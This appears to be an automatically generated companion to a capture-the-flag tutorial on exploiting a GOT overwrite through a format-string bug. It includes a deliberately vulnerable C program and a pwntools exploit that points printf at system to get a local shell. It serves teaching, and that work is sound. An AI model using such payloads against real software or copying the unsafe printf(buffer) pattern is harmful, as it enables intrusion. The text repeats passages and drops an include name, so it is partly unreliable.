# Exploiting a GOT overwrite

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2DE4C9131A167404`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/got-overwrite/exploiting-a-got-overwrite.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/got-overwrite/exploiting-a-got-overwrite.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

{% file src="../../../.gitbook/assets/got-overwrite-32.zip" caption="GOT Overwrite - 32-bit" %} The very simplest of possible GOT-overwrite binaries. Infinite loop which takes in your input and prints it out to you using printf - no buffer overflow, just format string. Let's assume ASLR is disabled - have a go yourself :\)

## Concept

{% file src="../../../.gitbook/assets/got-overwrite-32.zip" caption="GOT Overwrite - 32-bit" %} The very simplest of possible GOT-overwrite binaries. Infinite loop which takes in your input and prints it out to you using printf - no buffer overflow, just format string. Let's assume ASLR is disabled - have a go yourself :\)

## Objective

Reproduce the documented solution for Exploiting a GOT overwrite and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source
- Exploitation
- Exploitation (command 2)
- Final Exploit

## Tools

python, pwntools, file

## Phases

### exploitation: Source

{% file src="../../../.gitbook/assets/got-overwrite-32.zip" caption="GOT Overwrite - 32-bit" %} The very simplest of possible GOT-overwrite binaries. Infinite loop which takes in your input and prints it out to you using printf - no buffer overflow, just format string. Let's assume ASLR is disabled - have a go yourself :\)

```c
#include 

void vuln() {
    char buffer[300];
    
    while(1) {
        fgets(buffer, sizeof(buffer), stdin);

        printf(buffer);
        puts("");
    }
}

int main() {
    vuln();

    return 0;
}
```

### exploitation: Exploitation

As per usual, set it all up Now, to do the %n overwrite, we need to find the offset until we start reading the buffer. Looks like it's the 5th. Yes it is! Now, next time printf gets called on your input it'll actually be system! If the buffer is restrictive, you can always send /bin/sh to get you into a shell and run longer commands.

```python
from pwn import *

elf = context.binary = ELF('./got_overwrite-32')
libc = elf.libc
libc.address = 0xf7dc2000       # ASLR disabled

p = process()
```

**Expected:** $ ./got_overwrite 

%p %p %p %p %p %p
0x12c 0xf7fa7580 0x8049191 0x340 0x25207025 0x70252070
...
$./got_overwrite
 
%5$p
0x70243525

### exploitation: Exploitation (command 2)

As per usual, set it all up Now, to do the %n overwrite, we need to find the offset until we start reading the buffer. Looks like it's the 5th. Yes it is! Now, next time printf gets called on your input it'll actually be system! If the buffer is restrictive, you can always send /bin/sh to get you into a shell and run longer commands.

```python
payload = fmtstr_payload(5, {elf.got['printf'] : libc.sym['system']})
p.sendline(payload)

p.clean()

p.interactive()
```

**Expected:** $ ./got_overwrite 

%p %p %p %p %p %p
0x12c 0xf7fa7580 0x8049191 0x340 0x25207025 0x70252070
...
$./got_overwrite
 
%5$p
0x70243525

### exploitation: Final Exploit

Perform the documented Final Exploit step.

```python
from pwn import *

elf = context.binary = ELF('./got_overwrite-32')
libc = elf.libc
libc.address = 0xf7dc2000       # ASLR disabled

p = process()

payload = fmtstr_payload(5, {elf.got['printf'] : libc.sym['system']})
p.sendline(payload)

p.clean()

p.sendline('/bin/sh')

p.interactive()
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/got-overwrite/exploiting-a-got-overwrite.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/got-overwrite/exploiting-a-got-overwrite.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
